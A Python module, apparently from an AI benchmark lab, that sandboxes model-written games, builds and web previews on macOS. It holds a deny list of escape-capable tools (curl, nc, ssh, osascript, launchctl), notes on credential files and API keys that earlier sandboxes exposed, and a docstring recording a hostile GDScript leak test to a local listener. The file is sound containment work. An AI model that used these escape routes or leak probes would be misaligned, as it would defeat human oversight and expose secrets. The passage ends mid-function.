"""Safe artifact viewing, workspace inspection, and MBP local launcher/builder for saved benchmark runs.

Security invariants:
- Never serves candidate HTML/SVG/JS on the lab's own HTTP origin.
- `read_media` strictly whitelists static binary media (images, audio, video, PDF) with a size cap.
- `extract_workspace` safely unpacks workspace.tar.gz into ROOT/runs/play/<run_id>, rejecting symlinks,
  hardlinks, absolute paths, `..` traversal, special devices, excessive file counts, and >512 MiB extraction.
- `open_native` hands one allowlisted, inert file to a macOS app on this Mac (SVG to Quick Look, text to the text
  editor, media to its default viewer). Never `.app`, `.command`, `.terminal`, `.webloc`, HTML or scripts.
- Godot runs under `sandbox-exec` (sandbox_profile): no network, DNS, LaunchServices opens, AppleEvents or pasteboard,
  no exec of other programs, no reads of secrets or ~/projects outside the game, writes only to the play dir and
  Godot's own data/cache/temp folders. It refuses to run if sandbox-exec is missing.
- Web app previews run on an ephemeral localhost-only server (127.0.0.1:<random_port>) completely isolated
  from the lab's origin so candidate JS cannot call lab APIs.
"""
from functools import partial
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import mimetypes
import os
from pathlib import Path
import re
import shutil
import stat
import subprocess
import tarfile
import urllib.parse
import threading
import time

import runs_view

ROOT = Path(__file__).resolve().parent
PLAY_ROOT = ROOT / "runs" / "play"
MEDIA_MAX = 24 * 1024 * 1024
EXTRACT_MAX_BYTES = 512 * 1024 * 1024
EXTRACT_MAX_FILES = 10000

SAFE_MEDIA_MIME = {
    ".png": "image/png",
    ".jpg": "image/jpeg",
    ".jpeg": "image/jpeg",
    ".webp": "image/webp",
    ".gif": "image/gif",
    ".wav": "audio/wav",
    ".mp3": "audio/mpeg",
    ".ogg": "audio/ogg",
    ".m4a": "audio/mp4",
    ".mp4": "video/mp4",
    ".webm": "video/webm",
    ".pdf": "application/pdf",
}

NATIVE_TEXT_EXTS = {".txt", ".md", ".json", ".csv", ".log"}
NATIVE_OPEN_EXTS = set(SAFE_MEDIA_MIME) | {".svg"} | NATIVE_TEXT_EXTS
NATIVE_MAX = 64 * 1024 * 1024

IMAGE_EXTS = {".png", ".jpg", ".jpeg", ".webp", ".gif"}
AUDIO_EXTS = {".wav", ".mp3", ".ogg", ".m4a"}
VIDEO_EXTS = {".mp4", ".webm"}

_preview_lock = threading.Lock()
_preview_servers = {}  # run_id -> {"port": int, "dir": str, "server": ThreadingHTTPServer}
_inspect_cache = {}    # (tar_path, mtime) -> dict


def _tar_for_run(run_id):
    path = runs_view.find_run(run_id)
    tar = path / "workspace.tar.gz"
    try:
        info = os.lstat(tar)
    except OSError:
        return None
    if not stat.S_ISREG(info.st_mode) or info.st_size > runs_view.TAR_MAX:
        return None
    return tar


def read_media(run_id, rel):
    """Read a strictly whitelisted media file from a run's workspace.tar.gz. Returns (bytes, mime)."""
    rel = runs_view.check_path(rel)
    ext = Path(rel).suffix.lower()
    mime = SAFE_MEDIA_MIME.get(ext)
    if not mime:
        raise ValueError(f"Unsupported media type '{ext or 'none'}'. HTML/SVG/JS are never served directly.")
    tar = _tar_for_run(run_id)
    if not tar:
        raise ValueError("No saved workspace.tar.gz for this run.")
    with tarfile.open(tar, "r:gz") as archive:
        for member in archive:
            name = member.name[2:] if member.name.startswith("./") else member.name
            if name != rel:
                continue
            if not member.isreg():
                raise ValueError("Not a regular file.")
            if member.size > MEDIA_MAX:
                raise ValueError("Media file exceeds 24 MiB browser preview limit.")
            fh = archive.extractfile(member)
            data = fh.read(MEDIA_MAX + 1) if fh else b""
            if len(data) > MEDIA_MAX:
                raise ValueError("Media file exceeds 24 MiB browser preview limit.")
            return data, mime
    raise ValueError("Media file not found in workspace.tar.gz.")


def read_media_any(run_id, rel, hosts):
    """Whitelisted media bytes for a live run (from its host) or a saved run (from workspace.tar.gz)."""
    rel = runs_view.check_path(rel)
    mime = SAFE_MEDIA_MIME.get(Path(rel).suffix.lower())
    if not mime:
        raise ValueError("Unsupported media type. HTML/SVG/JS are never served directly.")
    live = runs_view.workspace_media(run_id, rel, hosts)
    if live is not None:
        return live, mime
    return read_media(run_id, rel)


def _tar_member_bytes(run_id, rel):
    tar = _tar_for_run(run_id)
    if not tar:
        raise ValueError("No saved workspace.tar.gz for this run.")
    with tarfile.open(tar, "r:gz") as archive:
        for member in archive:
            name = member.name[2:] if member.name.startswith("./") else member.name
            if name != rel:
                continue
            if not member.isreg():
                raise ValueError("Not a regular file.")
            if member.size > NATIVE_MAX:
                raise ValueError("File exceeds the 64 MiB open-on-Mac limit.")
            fh = archive.extractfile(member)
            return fh.read(NATIVE_MAX + 1) if fh else b""
    raise ValueError("File not found in workspace.tar.gz.")


def _file_bytes(run_id, rel, hosts):
    ext = Path(rel).suffix.lower()
    listing = runs_view.workspace(run_id, hosts)
    if listing["source"] == "host":
        if ext in SAFE_MEDIA_MIME:
            return runs_view.workspace_media(run_id, rel, hosts)
        found = runs_view.workspace_file(run_id, rel, hosts)
        if found.get("binary") or found.get("truncated") or found.get("text") is None:
            raise ValueError("Only small text files can be opened from a live run.")
        return found["text"].encode("utf-8")
    if listing["source"] == "tar":
        return _tar_member_bytes(run_id, rel)
    raise ValueError(listing.get("note") or "No workspace.")


def _write_open_copy(run_id, rel, data):
    """Write data to runs/play/<run_id>/.open/<rel>, creating each folder ourselves and never following a symlink."""
    PLAY_ROOT.mkdir(parents=True, exist_ok=True)
    parts = rel.split("/")
    cur = PLAY_ROOT
    for part in [run_id, ".open"] + parts[:-1]:
        cur = cur / part
        if cur.is_symlink():
            raise ValueError("Refusing to write through a symlinked folder.")
        cur.mkdir(exist_ok=True)
    target = cur / parts[-1]
    if target.is_symlink():
        target.unlink()
    fd = os.open(target, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o644)
    with os.fdopen(fd, "wb") as out:
        out.write(data)
    return target


def open_native(run_id, rel, hosts):
    """Copy one allowlisted file out of a run's workspace and open it with a macOS app on this Mac."""
    if not runs_view.RUN_ID.fullmatch(str(run_id or "")):
        raise ValueError("Invalid run id.")
    rel = runs_view.check_path(rel)
    ext = Path(rel).suffix.lower()
    if ext not in NATIVE_OPEN_EXTS:
        raise ValueError(f"'{ext or 'no extension'}' files are not opened natively (only inert media, SVG and text).")
    data = _file_bytes(run_id, rel, hosts)
    if data is None or len(data) > NATIVE_MAX:
        raise ValueError("File is missing or exceeds the 64 MiB open-on-Mac limit.")
    target = _write_open_copy(run_id, rel, data)
    if ext == ".svg":
        argv, app = ["qlmanage", "-p", str(target)], "Quick Look"
    elif ext in NATIVE_TEXT_EXTS:
        argv, app = ["open", "-t", str(target)], "the default text editor"
    else:
        argv, app = ["open", str(target)], "its default app"
    subprocess.Popen(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    return {"ok": True, "message": f"Opened {Path(rel).name} in {app} on this Mac.", "path": str(target)}


def archive_path(run_id):
    tar = _tar_for_run(run_id)
    if not tar:
        raise ValueError("No saved workspace.tar.gz for this run.")
    return tar


def _godot_version(app):
    """(major, minor, patch) from an app bundle's Info.plist, without running it."""
    import plistlib
    try:
        with open(app / "Contents" / "Info.plist", "rb") as fh:
            ver = str(plistlib.load(fh).get("CFBundleShortVersionString") or "")
    except (OSError, ValueError):
        return None
    nums = [int(x) for x in ver.split(".")[:3] if x.isdigit()]
    return tuple(nums + [0] * (3 - len(nums))) if nums else None


def find_godot_binary():
    """The newest installed non-Mono Godot in /Applications (games built on the hosts target 4.7.2; an older editor
    would open a newer project with a warning or not at all), then any godot on PATH."""
    best = None
    for app in Path("/Applications").glob("Godot*.app"):
        exe = app / "Contents" / "MacOS" / "Godot"
        ver = _godot_version(app)
        if "mono" in app.name.lower() or not ver or not (exe.is_file() and os.access(exe, os.X_OK)):
            continue
        if best is None or ver > best[0]:
            best = (ver, str(exe))
    if best:
        return best[1]
    return shutil.which("godot") or shutil.which("godot4")


def _sb_str(path):
    return '"' + str(path).replace("\\", "\\\\").replace('"', '\\"') + '"'


# Preference writes go through cfprefsd, which (deny user-preference-write) does not stop (tested 26 Nov: `defaults
# write` still succeeded). Model code that can set another app's preferences can make it run a command later
# (Terminal's startup command, for one), so the preference service is cut off when BLOCK_PREFS is on.
BLOCK_PREFS = True
HOME_READABLE = ("Library/Fonts",)   # under $HOME, besides the game folder and its own writable folders


def sandbox_profile(binary, play_dir, exec_dirs=()):
    """macOS sandbox for model-written code: games (Godot, `bench/run.sh play`) and builds. Tested 26 Nov 2026 with
    hostile GDScript and hostile build scripts, and with the golf game and the C++ typing tutor.

    - No network of any kind (including unix sockets and DNS), no LaunchServices opens, AppleEvents or pasteboard, no
      launchd jobs, no keychain services, no preference service (BLOCK_PREFS), no Background Task Management.
    - Reads: nothing under $HOME except the game folder, the folders it may write and ~/Library/Fonts (file metadata
      stays readable: paths must resolve). Before 26 Nov it could read ~/.codex/auth.json, ~/.gemini, shell history.
    - Writes: the game folder, Godot's own data/cache/saved-state folders, this user's temp dirs.
    - Exec: only `binary`; for builds (`exec_dirs`) also the toolchain folders and the play folder. The named
      DENIED_TOOLS are friction, not the boundary: a copy or a compiled program gets past a path rule, so what those
      tools could do is blocked at the service (job creation, mach services, AppleEvents, lsopen, network, files).
    launchservicesd stays reachable: AppKit needs it to start (Godot exits 134 without it).
    Proof 2026-11-26: a GDScript OS.shell_open("http://127.0.0.1:18997/leak...") reached the browser once unsandboxed
    (logged by a local listener) and zero times in three sandboxed attempts (headless, windowed, browser already open)."""
    home = Path.home()
    import tempfile
    user_tmp = Path(tempfile.gettempdir()).resolve()  # macOS: /private/var/folders/<..>/T, the per-user temp dir
    temp = [str(user_tmp)] + ([str(user_tmp.parent / "C")] if user_tmp.name == "T" else [])
    writable = [play_dir, home / "Library/Application Support/Godot", home / "Library/Caches/Godot",
                home / "Library/Saved Application State/org.godotengine.godot.savedState"] + [t for t in temp if t]
    readable = [play_dir] + writable[1:4] + [home / d for d in HOME_READABLE]
    services = ['(global-name "com.apple.secd")', '(global-name "com.apple.securityd")',
                '(global-name "com.apple.SecurityServer")', '(global-name "com.apple.security.agent")',
                '(global-name "com.apple.backgroundtaskmanagementagent")']
    if BLOCK_PREFS:
        services += ['(global-name "com.apple.cfprefsd.daemon")', '(global-name "com.apple.cfprefsd.agent")']
    return "\n".join([
        "(version 1)", "(allow default)",
        "(deny network*)", "(deny appleevent-send)", "(deny lsopen)", "(deny job-creation)",
        "(deny user-preference-write)",
        '(deny mach-lookup (global-name-prefix "com.apple.lsd") (global-name "com.apple.dnssd.service") '
        '(global-name "com.apple.mDNSResponder") (global-name "com.apple.pasteboard.1") '
        '(global-name "com.apple.coreservices.quarantine-resolver"))',
        "(deny mach-lookup " + " ".join(services) + ")",
        "(deny process-exec)", f"(allow process-exec (literal {_sb_str(binary)}))",
        *([f"(allow process-exec " + " ".join(f"(subpath {_sb_str(d)})" for d in exec_dirs) + ")"] if exec_dirs else []),
        *(["(deny process-exec " + " ".join(f"(literal {_sb_str(b)})" for b in DENIED_TOOLS) + ")"] if exec_dirs else []),
        f"(deny file-read* (subpath {_sb_str(home)}))",
        f"(allow file-read-metadata (subpath {_sb_str(home)}))",
        "(allow file-read* " + " ".join(f"(subpath {_sb_str(d)})" for d in readable) + ")",
        "(deny file-write*)",
        "(allow file-write* " + " ".join(f"(subpath {_sb_str(w)})" for w in writable)
        + ' (literal "/dev/null") (literal "/dev/dtracehelper"))',
    ])


def sandboxed(argv, play_dir, exec_dirs=()):
    """Wrap argv in sandbox-exec when it exists (it ships with macOS); refuse to run unsandboxed otherwise."""
    sb = shutil.which("sandbox-exec") or ("/usr/bin/sandbox-exec" if Path("/usr/bin/sandbox-exec").exists() else None)
    if not sb:
        raise ValueError("sandbox-exec is not available, so model-written code will not be run on this Mac.")
    return [sb, "-p", sandbox_profile(argv[0], play_dir, exec_dirs), *argv]


# A build runs model-written CMake/Make/shell code, so it runs under the same sandbox as a game (no network, no secrets,
# writes only to the play folder and temp), with the toolchain allowed to execute.
TOOLCHAIN_DIRS = ("/bin", "/usr/bin", "/usr/sbin", "/usr/libexec", "/opt/homebrew", "/usr/local",
                  "/Library/Developer/CommandLineTools", "/Applications/Xcode.app")
# Inside those folders, tools a build never needs and an escape would: launchd jobs, AppleScript, LaunchServices,
# the keychain, privilege, remote shells, the clipboard and screen, system preferences. Denied by name (the profile
# also denies job creation, the keychain services, AppleEvents, lsopen and all network).
DENIED_TOOLS = ("/bin/launchctl", "/usr/bin/osascript", "/usr/bin/osacompile", "/usr/bin/open", "/usr/bin/security",
                "/usr/bin/sudo", "/usr/bin/su", "/usr/bin/login", "/usr/bin/ssh", "/usr/bin/scp", "/usr/bin/sftp",
                "/usr/bin/ssh-add", "/usr/bin/ssh-agent", "/usr/bin/pbcopy", "/usr/bin/pbpaste", "/usr/sbin/screencapture",
                "/usr/bin/defaults", "/usr/bin/tccutil", "/usr/bin/curl", "/usr/bin/nc", "/usr/bin/automator",
                "/usr/bin/shortcuts", "/usr/sbin/networksetup", "/usr/bin/dscl", "/usr/bin/plutil",
                "/opt/homebrew/bin/gh", "/opt/homebrew/bin/curl", "/opt/homebrew/bin/wget", "/opt/homebrew/bin/ssh")
BUILD_TIMEOUT_S = 300
PLAY_SETTLE_S = 4


def _brew_prefix():
    for pfx in ("/opt/homebrew", "/usr/local"):
        if Path(pfx, "lib").is_dir() and Path(pfx, "bin", "brew").exists():
            return pfx
    return None


def minimal_env():
    """What model-written code may see of the lab's environment: nothing secret. The lab server inherits API keys and
    tokens from the shell that started it (seen 26 Nov: GEMINI_API_KEY, GITHUB_MCP_TOKEN and others); a build or game
    could copy them into files a web preview then serves to a page with network access."""
    keep = {k: os.environ[k] for k in ("HOME", "USER", "LOGNAME", "LANG", "LC_ALL", "LC_CTYPE", "TMPDIR")
            if k in os.environ}
    return {**keep, "PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "SHELL": "/bin/bash"}


def build_env():
    """The model built on Linux, where SDL2/freetype live on the default library path. On a Mac they are under
    Homebrew's prefix, which CMake projects that link pkg-config names (not full paths) never pass to the linker.
    CMake seeds its flags from these variables on the first configure."""
    env = minimal_env()
    pfx = _brew_prefix()
    if pfx:
        env["PATH"] = f"{pfx}/bin:" + env.get("PATH", "/usr/bin:/bin")
        env["LDFLAGS"] = f"-L{pfx}/lib " + env.get("LDFLAGS", "")
        for var in ("CFLAGS", "CXXFLAGS", "CPPFLAGS"):
            env[var] = f"-I{pfx}/include " + env.get(var, "")
        env["CMAKE_PREFIX_PATH"] = pfx
    return env


# Monospace first: grid layouts (a typing tutor, a terminal-style UI) size every cell from the font, and Linux
# builds expect DejaVu Sans Mono. Arial Unicode (wider coverage, but proportional) is the fallback.
MAC_FONTS = ("/System/Library/Fonts/SFNSMono.ttf", "/System/Library/Fonts/Supplemental/Arial Unicode.ttf",
             "/Library/Fonts/Arial Unicode.ttf")
FONT_ENV = re.compile(rb'getenv\(\s*"([A-Z][A-Z0-9_]{0,40}FONT[A-Z0-9_]{0,40})"\s*\)')
SOURCE_EXTS = {".c", ".cc", ".cpp", ".cxx", ".h", ".hpp", ".py", ".js", ".ts", ".rs", ".go", ".sh"}


def font_env(play_dir):
    """Linux builds look for fonts under /usr/share/fonts, which a Mac does not have. Point any font variable the
    workspace's own source reads with getenv("...FONT...") at a Unicode TrueType font that ships with macOS."""
    font = next((f for f in MAC_FONTS if Path(f).is_file()), None)
    names = set()
    if not font:
        return {}
    root = Path(play_dir)
    for f in root.rglob("*"):
        if len(names) >= 8 or f.suffix.lower() not in SOURCE_EXTS or f.is_symlink() or not f.is_file():
            continue
        if any(part in ("build", "node_modules", ".git") for part in f.relative_to(root).parts[:-1]):
            continue
        try:
            if f.stat().st_size <= 2 << 20:
                names.update(m.decode() for m in FONT_ENV.findall(f.read_bytes()))
        except OSError:
            continue
    return {n: font for n in sorted(names)}


LOG_ROOT = PLAY_ROOT.parent / "play-logs"   # written by the lab only; the sandbox cannot write here


def safe_dir(path):
    """Make (or reuse) the folder `path` without following a symlink anywhere a sandboxed process could have put one.
    The parent is opened with O_NOFOLLOW and the folder is made and checked relative to it (mkdirat/openat), so a link
    swapped in between steps is seen, removed (the link itself, never its target) and replaced by a real folder."""
    path = Path(path)
    pfd = os.open(path.parent, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW)
    try:
        for _ in range(3):
            try:
                os.mkdir(path.name, 0o700, dir_fd=pfd)
            except FileExistsError:
                pass
            try:
                os.close(os.open(path.name, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW, dir_fd=pfd))
                return path
            except OSError:
                os.unlink(path.name, dir_fd=pfd)   # a symlink or a file in the way
        raise OSError(f"could not make a real folder at {path}")
    finally:
        os.close(pfd)


def open_host_log(name):
    """A log the lab writes (stdout of a sandboxed process), outside the play folder, opened without following links."""
    LOG_ROOT.mkdir(parents=True, exist_ok=True)
    path = LOG_ROOT / (re.sub(r"[^A-Za-z0-9._-]", "_", name)[:120] + ".log")
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o600)
    return path, os.fdopen(fd, "w")


def drop_foreign_cmake_caches(play_dir):
    """A workspace carries the build folder from the run box; its CMakeCache.txt names /work/... and CMake refuses to
    reuse it here. Remove any cache folder (inside play_dir, not a symlink) whose source directory is not this one."""
    root = Path(play_dir).resolve()
    removed = []
    for cache in sorted(root.glob("**/CMakeCache.txt")):
        folder = cache.parent
        if folder == root or folder.is_symlink() or root not in folder.resolve().parents:
            continue
        try:
            home = next((ln.split("=", 1)[1].strip() for ln in cache.read_text(errors="replace").splitlines()
                         if ln.startswith("CMAKE_HOME_DIRECTORY:")), "")
        except OSError:
            continue
        if home and Path(home).resolve() != root and root not in Path(home).resolve().parents:
            shutil.rmtree(folder, ignore_errors=True)
            removed.append(str(folder.relative_to(root)))
    return removed


def _run_sandboxed(argv, play_dir, env):
    res = subprocess.run(sandboxed(argv, play_dir, TOOLCHAIN_DIRS + (str(play_dir),)), cwd=play_dir, env=env,
                         capture_output=True, text=True, timeout=BUILD_TIMEOUT_S)
    return res.returncode == 0, (res.stdout or "") + (res.stderr or "")


def inspect_workspace(run_dir):
    """Fast cached summary of saved workspace artifacts: launchable project types + media gallery entries."""
    tar = run_dir / "workspace.tar.gz"
    try:
        st = os.lstat(tar)
    except OSError:
        return {"has_tar": False, "launch_kinds": [], "media": []}
    if not stat.S_ISREG(st.st_mode) or st.st_size > runs_view.TAR_MAX:
        return {"has_tar": False, "launch_kinds": [], "media": []}
    key = (str(tar), st.st_mtime, st.st_size)
    if key in _inspect_cache:
        return _inspect_cache[key]

    has_godot = False
    has_html = False
    has_pkg = False
    has_cpp = False
    has_py = False
    media = []
    file_count = 0
    try:
        with tarfile.open(tar, "r:gz") as archive:
            for member in archive:
                if not member.isreg():
                    continue
                file_count += 1
                name = member.name[2:] if member.name.startswith("./") else member.name
                if not name or name.startswith("/") or ".." in name.split("/"):
                    continue
                low = name.lower()
                base = os.path.basename(low)
                ext = Path(low).suffix
                if base == "project.godot":
                    has_godot = True
                elif base == "index.html" or (ext == ".html" and "/" not in name):
                    has_html = True
                elif base == "package.json" and "/" not in name:
                    has_pkg = True
                elif base in ("cmakelists.txt", "makefile") and "/" not in name:
                    has_cpp = True
                elif base in ("main.py", "app.py") and "/" not in name:
                    has_py = True
                if ext in SAFE_MEDIA_MIME and len(media) < 24 and member.size <= MEDIA_MAX:
                    kind = "image" if ext in IMAGE_EXTS else "audio" if ext in AUDIO_EXTS else "video" if ext in VIDEO_EXTS else "pdf"
                    media.append({"path": name, "kind": kind, "size": member.size})
    except (OSError, tarfile.TarError):
        return {"has_tar": True, "tar_mb": round(st.st_size / 1048576.0, 2), "launch_kinds": ["finder"], "media": []}

    kinds = []
    if has_godot:
        kinds.append("godot")
    if has_html or has_pkg:
        kinds.append("web")
    if has_cpp or has_pkg:
        kinds.append("build")
    if has_py and not kinds:
        kinds.append("python")
    kinds.append("finder")

    info = {
        "has_tar": True,
        "tar_mb": round(st.st_size / 1048576.0, 2),
        "file_count": file_count,
        "launch_kinds": kinds,
        "godot_available": bool(find_godot_binary()) if has_godot else None,
        "media": media,
    }
    _inspect_cache[key] = info
    return info


def extract_workspace(run_id, force=False, dest=None):
    """Safely unpack a run's workspace.tar.gz into ROOT/runs/play/<run_id> (or `dest`). Never follows symlinks."""
    tar = _tar_for_run(run_id)
    if not tar:
        raise ValueError("No saved workspace.tar.gz for this run.")
    dest = dest or PLAY_ROOT / run_id
    marker = dest / ".extracted-mtime"
    tar_mtime = str(tar.stat().st_mtime)
    if not force and dest.is_dir() and marker.is_file() and marker.read_text().strip() == tar_mtime:
        return dest

    dest.parent.mkdir(parents=True, exist_ok=True)
    if dest.exists():
        if dest.is_symlink():
            raise ValueError("Refusing to remove symlinked play directory.")
        shutil.rmtree(dest)
    dest.mkdir(parents=True, exist_ok=True)
    dest_real = dest.resolve()

    total_bytes = 0
    count = 0
    with tarfile.open(tar, "r:gz") as archive:
        for member in archive:
            name = member.name[2:] if member.name.startswith("./") else member.name
            if not name or name == ".":
                continue
            parts = name.split("/")
            if name.startswith("/") or any(p in ("", ".", "..") for p in parts):
                continue
            if member.issym() or member.islnk() or not (member.isreg() or member.isdir()):
                continue
            target = (dest / name).resolve()
            if dest_real not in target.parents and target != dest_real:
                continue
            count += 1
            if count > EXTRACT_MAX_FILES:
                raise ValueError("Workspace archive exceeds maximum file count.")
            if member.isdir():
                target.mkdir(parents=True, exist_ok=True)
            else:
                total_bytes += member.size
                if total_bytes > EXTRACT_MAX_BYTES:
                    raise ValueError("Workspace archive exceeds 512 MiB extraction limit.")
                target.parent.mkdir(parents=True, exist_ok=True)
                fh = archive.extractfile(member)
                if fh is not None:
                    with open(target, "wb") as out:
                        shutil.copyfileobj(fh, out)
                    if member.mode & 0o111:
                        try:
                            os.chmod(target, 0o755)
                        except OSError:
                            pass
    marker.write_text(tar_mtime + "\n")
    return dest


def open_beneath(root, parts):
    """`root` is a path or an open folder fd (it is duplicated, never consumed).
    Open root/parts[0]/... one level at a time with O_NOFOLLOW, each step relative to the folder opened before
    it, so no component can be a symlink and nothing can be swapped between a check and the open. Returns an fd."""
    fd = os.dup(root) if isinstance(root, int) else os.open(root, os.O_RDONLY | os.O_DIRECTORY)
    try:
        for part in parts:
            if part in ("", ".", "..") or "/" in part or "\0" in part:
                raise PermissionError(part)
            nfd = os.open(part, os.O_RDONLY | os.O_NOFOLLOW, dir_fd=fd)
            os.close(fd)
            fd = nfd
        return fd
    except BaseException:
        os.close(fd)
        raise


class _RootFd:
    """The served folder's fd, shared by the request threads. A request borrows it (dup under the lock) and the fd is
    closed only once the preview is stopped and no request holds it, so a closed fd number that the process reuses
    for another file can never be read by a request still in flight."""

    def __init__(self, fd):
        self._fd, self._users, self._closed = fd, 0, False
        self._lock = threading.Lock()

    def acquire(self):
        with self._lock:
            if self._closed:
                return None
            self._users += 1
            return self._fd

    def release(self):
        with self._lock:
            self._users -= 1
            self._maybe_close()

    def close(self):
        with self._lock:
            self._closed = True
            self._maybe_close()

    def _maybe_close(self):
        if self._closed and self._users == 0 and self._fd >= 0:
            os.close(self._fd)
            self._fd = -1


class _IsolatedStaticHandler(BaseHTTPRequestHandler):
    """Serves one play folder to the browser, read-only. A sandboxed build or a running game can create symlinks or
    swap files there, so every file (including a folder's index.html) is opened with open_beneath: a symlink
    anywhere in the path, '..', or anything but a regular file is a 404. No directory listings.
    The CSP keeps fetch/XHR/WebSocket/forms on the preview's own origin. It cannot stop a page navigating away with
    data in the URL; what keeps secrets out is that the preview serves only this folder and the sandbox that built
    it cannot read anything under $HOME but the game folder."""

    server_version = "LabPreview"
    sys_version = ""

    timeout = 15   # a stalled client cannot hold the folder fd open for long

    def __init__(self, *args, root=None, **kwargs):
        self.root = root         # _RootFd: the served folder, opened once by _start_web_preview; never a path name
        super().__init__(*args, **kwargs)

    def log_message(self, *args):
        pass

    def do_GET(self):
        self._serve(True)

    def do_HEAD(self):
        self._serve(False)

    def _headers(self, code, ctype=None, length=None, extra=()):
        self.send_response(code)
        for k, v in extra:
            self.send_header(k, v)
        if ctype:
            self.send_header("Content-Type", ctype)
        if length is not None:
            self.send_header("Content-Length", str(length))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Content-Security-Policy",
                         "default-src 'self' 'unsafe-inline' 'unsafe-eval' data: blob:; connect-src 'self'; "
                         "form-action 'self'; base-uri 'self'")
        self.end_headers()

    def _not_found(self, body):
        msg = b"Not found\n"
        self._headers(404, "text/plain; charset=utf-8", len(msg))
        if body:
            self.wfile.write(msg)

    def _serve(self, body):
        raw = urllib.parse.urlsplit(self.path).path
        parts = [p for p in urllib.parse.unquote(raw).split("/") if p]
        if any(p in (".", "..") or "\\" in p or "\0" in p for p in parts):
            return self._not_found(body)
        root_fd = self.root.acquire()
        if root_fd is None:          # the preview was stopped
            return self._not_found(body)
        try:
            try:
                fd = open_beneath(root_fd, parts)   # dups root_fd while this request holds it
            except OSError:
                return self._not_found(body)
        finally:
            self.root.release()
        try:
            st = os.fstat(fd)
            name = parts[-1] if parts else ""
            if stat.S_ISDIR(st.st_mode):
                if not raw.endswith("/"):
                    os.close(fd)
                    fd = -1
                    self._headers(301, length=0, extra=(("Location", raw + "/"),))
                    return
                try:
                    ifd = os.open("index.html", os.O_RDONLY | os.O_NOFOLLOW, dir_fd=fd)
                except OSError:
                    return self._not_found(body)
                os.close(fd)
                fd, name = ifd, "index.html"
                st = os.fstat(fd)
            if not stat.S_ISREG(st.st_mode):
                return self._not_found(body)
            ctype = mimetypes.guess_type(name)[0] or "application/octet-stream"
            if ctype.startswith("text/") or ctype in ("application/javascript", "application/json"):
                ctype += "; charset=utf-8"
            self._headers(200, ctype, st.st_size)
            if body:
                with os.fdopen(fd, "rb", closefd=True) as fh:
                    fd = -1
                    shutil.copyfileobj(fh, self.wfile)
        finally:
            if fd >= 0:
                os.close(fd)


def _close_preview(entry):
    try:
        entry["server"].shutdown()
        entry["server"].server_close()
    except OSError:
        pass
    root = entry.get("root")
    if root is not None:
        root.close()   # closes now, or when the last in-flight request lets go


def _start_web_preview(run_id, serve_dir, anchor=None):
    """Serve `serve_dir` on a fresh 127.0.0.1 port. The folder is opened once, from `anchor` (the play folder the lab
    extracted; default: serve_dir itself) one component at a time with O_NOFOLLOW, and the server keeps that fd for
    its life: a `dist` a build turned into a link to $HOME is refused here, and a link swapped in later is never
    followed (every request starts from the fd, not from a path name)."""
    serve_dir, anchor = Path(serve_dir), Path(anchor if anchor is not None else serve_dir)
    try:
        rel = serve_dir.relative_to(anchor).parts
    except ValueError:
        raise ValueError("The preview folder is not inside the play folder.") from None
    try:
        afd = os.open(anchor, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW)
        try:
            fd = open_beneath(afd, rel)
        finally:
            os.close(afd)
    except OSError:
        raise ValueError("The preview folder is a link or is not a folder; refusing to serve it.") from None
    if not stat.S_ISDIR(os.fstat(fd).st_mode):
        os.close(fd)
        raise ValueError("The preview folder is not a folder.")
    with _preview_lock:
        existing = _preview_servers.get(run_id)
        if existing and existing["dir"] == str(serve_dir):
            os.close(fd)
            return existing["port"]
        if existing:
            _close_preview(existing)
        root = _RootFd(fd)
        handler = partial(_IsolatedStaticHandler, root=root)
        server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True, name=f"preview-{run_id[:20]}").start()
        _preview_servers[run_id] = {"port": port, "dir": str(serve_dir), "server": server, "root": root}
        return port


def _find_subdir_with(root, filename):
    if (root / filename).is_file():
        return root
    for cand in sorted(root.rglob(filename)):
        if cand.is_file() and ".git" not in cand.parts and "node_modules" not in cand.parts:
            return cand.parent
    return None


FPS_LINE = re.compile(r"Project FPS: (\d+) \(([\d.]+) mspf\)")
DEVICE_LINE = re.compile(r"^(.*?) - ([\w+ ]+?) - Using Device(?: #\d+)?: (.+)$")


def parse_godot_perf(text):
    """Godot --print-fps output -> an unscored frame-time summary (None without any FPS line). The first two samples
    (loading) are dropped when there are more than four."""
    fps, mspf, device = [], [], {}
    for line in (text or "").splitlines():
        line = line.strip()
        if m := FPS_LINE.search(line):
            fps.append(int(m.group(1)))
            mspf.append(float(m.group(2)))
        elif line.startswith("Godot Engine v"):
            device["godot"] = line.split(" - ")[0][len("Godot Engine "):]
        elif (m := DEVICE_LINE.match(line)) and "api" not in device:
            device.update(api=m.group(1), renderer=m.group(2).strip(), device=m.group(3).strip())
    if not fps:
        return None
    if len(fps) > 4:
        fps, mspf = fps[2:], mspf[2:]
    srt, ms = sorted(fps), sorted(mspf)
    return {**device, "samples": len(fps), "seconds": len(fps), "fps_mean": round(sum(fps) / len(fps), 1),
            "fps_low_5pct": srt[int(len(srt) * 0.05)],
            "mspf_mean": round(sum(mspf) / len(mspf), 2), "mspf_p95": ms[min(len(ms) - 1, int(len(ms) * 0.95))],
            "vsync_capped": "V-Sync mode: Enabled" in text}


PERF_KEEP_LINES = 20_000     # ~5.5 h of once-a-second FPS lines; later ones are dropped
PERF_MAX_LINE = 4096         # a longer "line" (no newline) is discarded in pieces, never buffered whole


def _perf_lines(stream):
    """Read a game's stdout in fixed chunks and keep only the lines parse_godot_perf uses, capped in count and length,
    so a game printing without end costs neither disk nor memory (it writes to a pipe the lab drains)."""
    kept, buf = [], b""
    for chunk in iter(lambda: stream.read(65536), b""):
        buf += chunk
        *lines, buf = buf.split(b"\n")
        if len(buf) > PERF_MAX_LINE:
            buf = b""
        for raw in lines:
            if len(raw) > PERF_MAX_LINE or len(kept) >= PERF_KEEP_LINES:
                continue
            line = raw.decode("utf-8", "replace")
